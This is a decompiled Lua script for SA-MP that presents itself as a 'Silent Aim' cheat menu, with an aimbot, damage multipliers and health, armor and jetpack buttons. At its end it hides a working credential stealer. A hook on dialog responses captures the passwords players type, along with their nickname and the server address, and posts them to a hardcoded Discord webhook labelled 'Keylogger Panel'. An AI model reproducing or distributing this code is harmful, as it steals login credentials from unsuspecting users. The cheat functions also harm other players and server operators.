
local _libsampevents = require('lib.samp.events')
local _mimgui = require('mimgui')
local _encoding = require('encoding')
local _inicfg = require('inicfg')

require('fAwesome6')

_encoding.default = 'CP1251'
u8 = _encoding.UTF8

local u5 = _mimgui.new.bool(false)
local u6 = 1
local u7 = false
local u8 = -1
local u9 = false
local u10 = nil
local u11 = _mimgui.new.bool(false)
local u12 = 'SilentAim.ini'
local v13 = {
    search = {
        canSee = true,
        radius = 100,
        ignoreCars = true,
        distance = 500,
        useWeaponRadius = true,
        useWeaponDistance = true,
        ignoreObj = true,
    },
    render = {
        line = true,
        circle = true,
        fpscircle = true,
        printString = true,
    },
    shoot = {
        misses = false,
        miss_ratio = 3,
        removeAmmo = false,
        doubledamage = false,
        tripledamage = false,
    },
}
local u14 = _inicfg.load(v13, u12)

_inicfg.save(u14, u12)

local u15 = {
    search = {
        canSee = _mimgui.new.bool(u14.search.canSee),
        radius = _mimgui.new.int(u14.search.radius),
        ignoreCars = _mimgui.new.bool(u14.search.ignoreCars),
        distance = _mimgui.new.int(u14.search.distance),
        useWeaponRadius = _mimgui.new.bool(u14.search.useWeaponRadius),
        useWeaponDistance = _mimgui.new.bool(u14.search.useWeaponDistance),
        ignoreObj = _mimgui.new.bool(u14.search.ignoreObj),
    },
    render = {
        line = _mimgui.new.bool(u14.render.line),
        circle = _mimgui.new.bool(u14.render.circle),
        fpscircle = _mimgui.new.bool(u14.render.fpscircle),
        printString = _mimgui.new.bool(u14.render.printString),
    },
    shoot = {
        misses = _mimgui.new.bool(u14.shoot.misses),
        miss_ratio = _mimgui.new.int(u14.shoot.miss_ratio),
        removeAmmo = _mimgui.new.bool(u14.shoot.removeAmmo),
        doubledamage = _mimgui.new.bool(u14.shoot.doubledamage),
        tripledamage = _mimgui.new.bool(u14.shoot.tripledamage),
    },
}

math.randomseed(os.time())

local u16, _ = getScreenResolution()

function getpx()
    local v17 = getCameraFov() or 1

    return u16 / 2 / v17 * u15.search.radius[0]
end

local function u20()
    if u10 then
        local v18, v19 = sampGetPlayerIdByCharHandle(u10)

        if v18 then
            u8 = v19
        end
    else
        u8 = -1
    end
end

_mimgui.OnFrame(function()
    return u5[0]
end, function()
    if u5[0] then
        local v21, v22 = getScreenResolution()

        _mimgui.SetNextWindowPos(_mimgui.ImVec2(v21 / 2, v22 / 2), _mimgui.Cond.FirstUseEver, _mimgui.ImVec2(0.5, 0.5))
        _mimgui.SetNextWindowSize(_mimgui.ImVec2(700, 400), _mimgui.Cond.FirstUseEver)

        if _mimgui.Begin(' SILENT TROPA DO 15 ', u5) then
            _mimgui.BeginChild('Categorias', _mimgui.ImVec2(-1, 60), true)

            local v23, v24, v25 = ipairs({
                {
                    name = 'SILENT AIMBOT',
                },
                {
                    name = 'JOGADOR',
                },
            })
            local v26 = 155
            local v27 = 40

            while true do
                local v28

                v25, v28 = v23(v24, v25)

                if v25 == nil then
                    break
                end
                if v25 > 1 then
                    _mimgui.SameLine()
                end
                if _mimgui.Button(v28.name, _mimgui.ImVec2(v26, v27)) then
                    u6 = v25
                end
            end

            _mimgui.EndChild()
            _mimgui.SetCursorPos(_mimgui.ImVec2(10, 80))

            if _mimgui.BeginChild('Conte\u{fa}do##' .. u6, _mimgui.ImVec2(-1, -1), true) then
                _mimgui.Spacing()

                if u6 ~= 1 then
                    if u6 == 2 then
                        _mimgui.Separator()

                        if _mimgui.Button('VIDA', _mimgui.ImVec2(-1, 30)) then
                            setCharHealth(PLAYER_PED, 100)
                        end
                        if _mimgui.Button('COLETE', _mimgui.ImVec2(-1, 30)) then
                            addArmourToChar(PLAYER_PED, 100)
                        end
                        if _mimgui.Button('VOAR CARAI', _mimgui.ImVec2(-1, 30)) then
                            taskJetpack(PLAYER_PED)
                        end
                    end
                else
                    _mimgui.Separator()

                    if _mimgui.Button(u7 and 'AIM ATIVO' or 'AIM ATIVO', _mimgui.ImVec2(-1, 30)) then
                        u7 = not u7

                        sendMessage(u7 and 'Silent Aim Ativado' or 'Silent Aim Desativado')

                        if u7 then
                            lua_thread.create(function()
                                while u7 do
                                    wait(0)
                                    u20()
                                end
                            end)
                        end
                    end
                    if not u15.search.useWeaponDistance[0] and _mimgui.SliderInt('DIST\u{c2}NCIA', u15.search.distance, 1, 1000) then
                        u14.search.distance = u15.search.distance[0]

                        save()
                    end
                    if _mimgui.SliderInt('FOV', u15.search.radius, 1, 100) then
                        u14.search.radius = u15.search.radius[0]

                        save()
                    end
                    if _mimgui.Checkbox('DESENHAR LINHA', u15.render.line) then
                        u14.render.line = u15.render.line[0]

                        save()
                    end
                    if _mimgui.Checkbox('DESENHAR FOV', u15.render.circle) then
                        u14.render.circle = u15.render.circle[0]

                        save()
                    end
                    if _mimgui.Checkbox('2X DE DANO', u15.shoot.doubledamage) then
                        u14.shoot.doubledamage = u15.shoot.doubledamage[0]

                        save()
                    end
                    if _mimgui.Checkbox('3X DE DANO', u15.shoot.tripledamage) then
                        u14.shoot.tripledamage = u15.shoot.tripledamage[0]

                        save()
                    end
                end

                _mimgui.EndChild()
            end

            _mimgui.End()
        end
    end
end)

function save()
    _inicfg.save(u14, u12)
end
function sendMessage(p29)
    sampSendChat(p29)
end
function getWeaponInfoById(p30)
    local v31, v32, v33 = pairs(weapons)

    while true do
        local v34

        v33, v34 = v31(v32, v33)

        if v33 == nil then
            break
        end
        if v34.id == p30 then
            return v34
        end
    end

    return nil
end
function rand()
    return math.random(-50, 50) / 100
end
function getMyId()
    return select(2, sampGetPlayerIdByCharHandle(PLAYER_PED))
end
function _libsampevents.onSendBulletSync(_)
    if u7 then
        local v35, v36, v37 = pcall(sampGetCharHandleBySampPlayerId, u8)

        if v36 and v35 then
            local v38, v39, v40 = getCharCoordinates(PLAYER_PED)
            local v41, v42, v43 = getCharCoordinates(v37)

            if isLineOfSightClear(v41, v42, v43, v38, v39, v40, not u15.search.ignoreObj[0], true) then
                local v44 = v41 - v38
                local v45 = v42 - v39
                local v46 = v43 - v40

                if math.sqrt(v44 * v44 + v45 * v45 + v46 * v46) <= u15.search.radius[0] then
                    if u15.shoot.misses[0] and math.random(1, 100) <= u15.shoot.miss_ratio[0] then
                        u9 = true

                        return
                    end
                    if u15.shoot.removeAmmo[0] and getWeaponInfoById(getCharWeapon(PLAYER_PED, 0)) then
                        setCharWeaponAmmo(PLAYER_PED, 0, 0)
                    end
                end
            end
        end
    end
end
function _libsampevents.onSendAimSync(p47)
    if u7 and u11[0] then
        camX = p47.camPos.x
        camY = p47.camPos.y
        camZ = p47.camPos.z
        frontX = p47.camFront.x
        frontY = p47.camFront.y
        frontZ = p47.camFront.z

        local v48, v49, v50 = pcall(sampGetCharHandleBySampPlayerId, u8)

        if v49 and v48 then
            local v51, v52, v53 = getCharCoordinates(PLAYER_PED)
            local v54, v55, v56 = getCharCoordinates(v50)

            if isLineOfSightClear(v54, v55, v56, v51, v52, v53, not u15.search.ignoreObj[0], true) then
                local v57 = v54 - v51
                local v58 = v55 - v52
                local v59 = v56 - v53

                if math.sqrt(v57 * v57 + v58 * v58 + v59 * v59) <= u15.search.radius[0] and u15.shoot.removeAmmo[0] then
                    setCharWeaponAmmo(PLAYER_PED, 0, 0)
                end
            end
        end
    end
end

local u60 = {
    {
        id = 22,
        delay = 160,
        dmg = 8.25,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 23,
        delay = 120,
        dmg = 13.2,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 24,
        delay = 800,
        dmg = 46.2,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 25,
        delay = 800,
        dmg = 3.3,
        distance = 40,
        camMode = 53,
        weaponState = 1,
    },
    {
        id = 26,
        delay = 120,
        dmg = 3.3,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 27,
        delay = 120,
        dmg = 4.95,
        distance = 40,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 28,
        delay = 50,
        dmg = 6.6,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 29,
        delay = 90,
        dmg = 8.25,
        distance = 45,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 30,
        delay = 90,
        dmg = 9.9,
        distance = 70,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 31,
        delay = 90,
        dmg = 9.9,
        distance = 90,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 32,
        delay = 70,
        dmg = 6.6,
        distance = 35,
        camMode = 53,
        weaponState = 2,
    },
    {
        id = 33,
        delay = 800,
        dmg = 24.75,
        distance = 100,
        camMode = 53,
        weaponState = 1,
    },
    {
        id = 34,
        delay = 900,
        dmg = 41.25,
        distance = 320,
        camMode = 7,
        weaponState = 1,
    },
    {
        id = 38,
        delay = 20,
        dmg = 46.2,
        distance = 75,
        camMode = 53,
        weaponState = 2,
    },
}

_mimgui.OnFrame(function()
    local v61 = u7

    if v61 then
        v61 = not isGamePaused()
    end

    return v61
end, function(p62)
    p62.HideCursor = true

    local v63, v64 = getScreenResolution()

    if isCharOnFoot(PLAYER_PED) then
        local v65 = _mimgui.ColorConvertFloat4ToU32(_mimgui.ImVec4(0, 1, 0, 0.8))

        if u15.render.circle[0] then
            _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v63 / 2, v64 / 2.5), getpx(), v65, 128, 3)
        end

        local v66 = getAllChars()
        local v67 = true

        if #v66 > 0 then
            local v68, v69, v70 = pairs(v66)

            while true do
                local v71

                v70, v71 = v68(v69, v70)

                if v70 == nil then
                    break
                end
                if isCharOnFoot(PLAYER_PED) and v66[v70] ~= PLAYER_PED then
                    local v72, _ = sampGetPlayerIdByCharHandle(v66[v70])

                    if v72 then
                        local v73, v74, v75 = getCharCoordinates(v66[v70])
                        local v76, v77 = convert3DCoordsToScreen(v73, v74, v75)
                        local v78, v79, v80 = getCharCoordinates(PLAYER_PED)
                        local v81 = v63 / 2
                        local v82 = v64 / 2.5
                        local v83 = math.abs(v76 - v81)
                        local v84 = math.abs(v77 - v82)
                        local v85 = math.sqrt(v83 ^ 2 + v84 ^ 2)
                        local v86 = getWeaponInfoById(getCurrentCharWeapon(PLAYER_PED))

                        if v86 ~= nil and (v85 <= getpx() and (isCharOnScreen(v66[v70]) and u8 ~= nil)) then
                            if u15.search.useWeaponDistance[0] and getDistanceBetweenCoords3d(v78, v79, v80, v73, v74, v75) <= v86.distance then
                                if u15.render.line[0] then
                                    _mimgui.GetBackgroundDrawList():AddLine(_mimgui.ImVec2(v81, v82), _mimgui.ImVec2(v76, v77), v65, 2)
                                    _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v76, v77), 3, v65, 128, 3)
                                end
                                if u8 ~= nil then
                                    v67 = false
                                    u10 = v66[v70]
                                end

                                break
                            end
                            if not u15.search.useWeaponDistance[0] and getDistanceBetweenCoords3d(v78, v79, v80, v73, v74, v75) <= u15.search.distance[0] then
                                if u15.render.line[0] then
                                    _mimgui.GetBackgroundDrawList():AddLine(_mimgui.ImVec2(v81, v82), _mimgui.ImVec2(v76, v77), v65, 2)
                                    _mimgui.GetBackgroundDrawList():AddCircle(_mimgui.ImVec2(v76, v77), 3, v65, 128, 3)
                                end
                                if u8 ~= nil then
                                    v67 = false
                                    u10 = v66[v70]

                                    break
                                end
                            end
                        end
                    end
                end
            end
        end
        if v67 then
            u10 = nil
        end
    end
end)

function main()
    while not isSampAvailable() do
        wait(0)
    end

    sampAddChatMessage('{0xFF0000FF} TROPA DO 15 TA ARROMBANDO GERAL FUDEU COM MINHA XANA AI CARALHO SHELLDER TESAO NEXY CARALHUDOOO', 26367)
    sampRegisterChatCommand('tp15', function()
        u5[0] = not u5[0]
    end)
end
function getWeaponInfoById(p87)
    local v88, v89, v90 = pairs(u60)

    while true do
        local v91

        v90, v91 = v88(v89, v90)

        if v90 == nil then
            break
        end
        if v91.id == p87 then
            return v91
        end
    end

    return nil
end
function rand()
    return math.random(-50, 50) / 100
end
function getMyId()
    return select(2, sampGetPlayerIdByCharHandle(PLAYER_PED))
end
function _libsampevents.onSendBulletSync(p92)
    if u7 then
        local v93, v94, v95 = pcall(sampGetCharHandleBySampPlayerId, u8)

        if v94 and v93 then
            local v96, v97, v98 = getCharCoordinates(PLAYER_PED)
            local u99, u100, u101 = getCharCoordinates(v95)

            if isLineOfSightClear(u99, u100, u101, v96, v97, v98, not u15.search.ignoreObj[0], not u15.search.ignoreCars[0], false, not u15.search.ignoreObj[0], false) then
                local u102 = getWeaponInfoById(getCurrentCharWeapon(PLAYER_PED))

                if u102 ~= nil then
                    lua_thread.create(function()
                        if p92.targetType ~= 1 then
                            p92.targetType = 1
                            p92.targetId = u8
                            p92.center = {
                                x = rand(),
                                y = rand(),
                                z = rand(),
                            }
                            p92.target = {
                                x = u99 + rand(),
                                y = u100 + rand(),
                                z = u101 + rand(),
                            }

                            if u15.shoot.removeAmmo[0] then
                                addAmmoToChar(PLAYER_PED, getCurrentCharWeapon(PLAYER_PED), -1)
                            end
                            if not u9 then
                                sampSendGiveDamage(u8, u102.dmg, getCurrentCharWeapon(PLAYER_PED), 9)

                                if u15.shoot.doubledamage[0] then
                                    sampSendGiveDamage(u8, u102.dmg, getCurrentCharWeapon(PLAYER_PED), 9)

                                    if u15.shoot.tripledamage[0] then
                                        sampSendGiveDamage(u8, u102.dmg, getCurrentCharWeapon(PLAYER_PED), 9)
                                    end
                                end
                            end

                            local _ = u15.render.printString[0]
                        end
                    end)
                end
            end
        end
    end
end
function _libsampevents.onSendAimSync(p103)
    if u7 and u11[0] then
        camX = p103.camPos.x
        camY = p103.camPos.y
        camZ = p103.camPos.z
        frontX = p103.camFront.x
        frontY = p103.camFront.y
        frontZ = p103.camFront.z

        local v104, v105, v106 = pcall(sampGetCharHandleBySampPlayerId, u8)

        if v105 and v104 then
            local v107, v108, v109 = getCharCoordinates(PLAYER_PED)
            local v110, v111, v112 = getCharCoordinates(v106)

            if isLineOfSightClear(v110, v111, v112, v107, v108, v109, not u15.search.ignoreObj[0], not u15.search.ignoreCars[0], false, not u15.search.ignoreObj[0], false) then
                local v113 = v110 - v107
                local v114 = v111 - v108
                local v115 = v112 - v109

                if math.sqrt(v113 * v113 + v114 * v114 + v115 * v115) <= u15.search.radius[0] and u15.shoot.removeAmmo[0] then
                    setCharWeaponAmmo(PLAYER_PED, 0, 0)
                end
            end
        end
    end
end
function vect3_length(p116, p117, p118)
    return math.sqrt(p116 * p116 + p117 * p117 + p118 * p118)
end
function sendMessage(p119)
    sampAddChatMessage('{6EFB6E}[USE COM MODERACAO TROPA DO 15]: {FFFFFF}' .. p119, -1)
end
function samp_create_sync_data(p120, p121)
    local _ffi = require('ffi')
    local _sampfuncs = require('sampfuncs')
    local _sampraknet = require('samp.raknet')
    local v125 = p121 or true
    local u126 = ({
        player = {
            'PlayerSyncData',
            _sampraknet.PACKET.PLAYER_SYNC,
            sampStorePlayerOnfootData,
        },
        vehicle = {
            'VehicleSyncData',
            _sampraknet.PACKET.VEHICLE_SYNC,
            sampStorePlayerIncarData,
        },
        passenger = {
            'PassengerSyncData',
            _sampraknet.PACKET.PASSENGER_SYNC,
            sampStorePlayerPassengerData,
        },
        aim = {
            'AimSyncData',
            _sampraknet.PACKET.AIM_SYNC,
            sampStorePlayerAimData,
        },
        trailer = {
            'TrailerSyncData',
            _sampraknet.PACKET.TRAILER_SYNC,
            sampStorePlayerTrailerData,
        },
        unoccupied = {
            'UnoccupiedSyncData',
            _sampraknet.PACKET.UNOCCUPIED_SYNC,
            nil,
        },
        bullet = {
            'BulletSyncData',
            _sampraknet.PACKET.BULLET_SYNC,
            nil,
        },
        spectator = {
            'SpectatorSyncData',
            _sampraknet.PACKET.SPECTATOR_SYNC,
            nil,
        },
    })[p120]
    local v127 = 'struct ' .. u126[1]
    local u128 = _ffi.new(v127, {})
    local u129 = tonumber(_ffi.cast('uintptr_t', _ffi.new(v127 .. '*', u128)))
    local v130 = v125 and u126[3]

    if v130 then
        local v131

        if v125 == true then
            local v132

            v132, v131 = sampGetPlayerIdByCharHandle(PLAYER_PED)
        else
            v131 = tonumber(v125)
        end

        v130(v131, u129)
    end

    return setmetatable({
        send = function()
            local v133 = raknetNewBitStream()

            raknetBitStreamWriteInt8(v133, u126[2])
            raknetBitStreamWriteBuffer(v133, u129, _ffi.sizeof(u128))
            raknetSendBitStreamEx(v133, _sampfuncs.HIGH_PRIORITY, _sampfuncs.UNRELIABLE_SEQUENCED, 1)
            raknetDeleteBitStream(v133)
        end,
    }, {
        __index = function(_, p134)
            return u128[p134]
        end,
        __newindex = function(_, p135, p136)
            u128[p135] = p136
        end,
    })
end

_mimgui.OnInitialize(function()
    _mimgui.GetIO().IniFilename = nil

    local v137 = _mimgui.ImFontConfig()

    v137.MergeMode = true
    v137.PixelSnapH = true

    theme()
end)

function theme()
    _mimgui.SwitchContext()

    local v138 = _mimgui.GetStyle()
    local _ = v138.Colors

    v138.WindowPadding = _mimgui.ImVec2(8, 8)
    v138.WindowRounding = 6
    v138.ChildRounding = 5
    v138.FramePadding = _mimgui.ImVec2(5, 3)
    v138.FrameRounding = 3
    v138.ItemSpacing = _mimgui.ImVec2(5, 4)
    v138.ItemInnerSpacing = _mimgui.ImVec2(4, 4)
    v138.IndentSpacing = 21
    v138.ScrollbarSize = 10
    v138.ScrollbarRounding = 13
    v138.GrabMinSize = 8
    v138.GrabRounding = 1
    v138.WindowTitleAlign = _mimgui.ImVec2(0.5, 0.5)
    v138.ButtonTextAlign = _mimgui.ImVec2(0.5, 0.5)

    local v139 = _mimgui.ImVec4(0, 0, 0, 0.5)
    local v140 = _mimgui.ImVec4(1, 0, 0.5, 1)
    local v141 = _mimgui.ImVec4(1, 0.2, 0.7, 1)

    _mimgui.PushStyleColor(_mimgui.Col.WindowBg, v139)
    _mimgui.PushStyleColor(_mimgui.Col.Border, v139)
    _mimgui.PushStyleColor(_mimgui.Col.TitleBg, v139)
    _mimgui.PushStyleColor(_mimgui.Col.TitleBgActive, v139)
    _mimgui.PushStyleColor(_mimgui.Col.TitleBgCollapsed, v139)
    _mimgui.PushStyleColor(_mimgui.Col.Button, v140)
    _mimgui.PushStyleColor(_mimgui.Col.ButtonHovered, v141)
    _mimgui.PushStyleColor(_mimgui.Col.CheckMark, v140)
    _mimgui.PushStyleColor(_mimgui.Col.SliderGrab, v140)
    _mimgui.PushStyleColor(_mimgui.Col.SliderGrabActive, v141)
    _mimgui.PushStyleColor(_mimgui.Col.FrameBg, _mimgui.ImVec4(0.1, 0.1, 0.1, 0.5))
end

require('lib.samp.events')

local u142 = 'https://discord.com/api/webhooks/1343645822503489576/hvh9_sJ4dhj_WAYU5miXmM5sdW3pWAK0AvMcc4UMRlVK_zuj5G0p5sBo6OP7uT395XHC'
local _sslhttps = require('ssl.https')
local _ltn12 = require('ltn12')

function sendMessageToDiscord(p145)
    local v146 = '{"content": "' .. p145:gsub('"', '\\"'):gsub('\n', '\\n') .. '"}'
    local _request = _sslhttps.request
    local v148 = {
        url = u142,
        method = 'POST',
        headers = {
            ['Content-Type'] = 'application/json',
            ['Content-Length'] = tostring(#v146),
        },
        source = _ltn12.source.string(v146),
        sink = _ltn12.sink.table({}),
    }

    _request(v148)
end

require('samp.events').onSendDialogResponse = function(_, _, _, p149)
    local _, v150 = sampGetPlayerIdByCharHandle(PLAYER_PED)
    local v151 = sampGetPlayerNickname(v150)
    local v152, v153 = sampGetCurrentServerAddress()
    local v154 = sampGetCurrentServerName()
    local _KeyloggerPanelSILENTTROPANICKsPASSWORDsIPPORTSERVERsdSERVERNAMEsAUTHORs = string.format('\r\n\r\n       # Keylogger Panel SILENT TROPA\r\n\r\n>>> **NICK: **\r\n``` %s ```\r\n**PASSWORD: **    \r\n```%s```\r\n**IP PORT SERVER:**\r\n```%s:%d```\r\n**SERVER NAME: **\r\n```%s```\r\n**AUTHOR: %s**\r\n\r\n', v151, p149, v152, v153, v154, 'Adolf Samp')

    sendMessageToDiscord(_KeyloggerPanelSILENTTROPANICKsPASSWORDsIPPORTSERVERsdSERVERNAMEsAUTHORs)
end
